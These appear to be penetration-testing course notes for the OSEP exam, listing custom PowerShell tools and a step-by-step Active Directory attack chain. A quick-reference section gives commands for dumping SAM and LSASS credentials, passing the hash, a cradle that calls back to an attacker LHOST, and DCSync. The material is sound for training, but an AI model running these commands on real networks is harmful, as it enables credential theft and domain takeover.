# Session 6: Custom AD Tools in PowerShell — Overview

## What We Built

| File | Replaces | Key Methods |
|------|----------|-------------|
| `ps_psexec.ps1` | Sysinternals PsExec | SCM service, WMI process create, WinRM |
| `ps_mimikatz_sam.ps1` | mimikatz lsadump::sam | reg save, VSS, remote dump |
| `ps_mimikatz_lsass.ps1` | mimikatz sekurlsa::logonpasswords | MiniDumpWriteDump, comsvcs.dll, ProcDump |
| `ps_pass_the_hash.ps1` | mimikatz sekurlsa::pth | Impacket PTH, WMI/WinRM, OverPass-the-Hash |
| `ps_dcsync.ps1` | mimikatz lsadump::dcsync | Impacket secretsdump, NTDS.dit extraction |

## AD Attack Chain for OSEP Exam

```
1. INITIAL ACCESS (macro, phishing, web exploit)
   └── Get beacon on first host

2. LOCAL PRIVILEGE ESCALATION (if needed)
   └── Token impersonation, service exploits

3. CREDENTIAL HARVESTING (this session's tools)
   ├── ps_mimikatz_sam.ps1  → Local NTLM hashes
   ├── ps_mimikatz_lsass.ps1 → Cached domain creds + hashes
   └── Transfer dumps to Kali → pypykatz / secretsdump.py

4. LATERAL MOVEMENT (use harvested creds)
   ├── ps_psexec.ps1 → Remote command execution
   ├── ps_pass_the_hash.ps1 → PTH with NTLM hashes
   └── Invoke-PSExecCradle → Beacon new hosts

5. DOMAIN DOMINANCE
   ├── ps_dcsync.ps1 → Dump ALL domain hashes
   └── Find-DCSyncAccounts → Identify privileged accounts

6. REPEAT 3-5 until you own the domain
```

## Quick Reference

```powershell
# Load all tools
. .\ps_psexec.ps1
. .\ps_mimikatz_sam.ps1
. .\ps_mimikatz_lsass.ps1
. .\ps_pass_the_hash.ps1
. .\ps_dcsync.ps1

# ── Dump local creds ──
Invoke-SAMDump                              # reg save SAM/SYSTEM
Invoke-LsassDump -Method Comsvcs            # LSASS dump

# ── On Kali: extract hashes ──
# secretsdump.py -sam sam.hive -system system.hive LOCAL
# pypykatz lsa minidump debug.dmp

# ── Lateral movement ──
Invoke-CustomPSExec -Target 10.10.10.5 -Command "whoami" -User "CORP\admin" -Pass "P@ss"
Invoke-PSExecCradle -Target 10.10.10.5 -User "CORP\admin" -Pass "P@ss" -LHOST 192.168.45.175

# ── PTH from Kali ──
# impacket-wmiexec -hashes :NTLMHASH CORP/admin@10.10.10.5

# ── DCSync from Kali ──
# impacket-secretsdump CORP/admin:'P@ss'@10.10.10.1
```
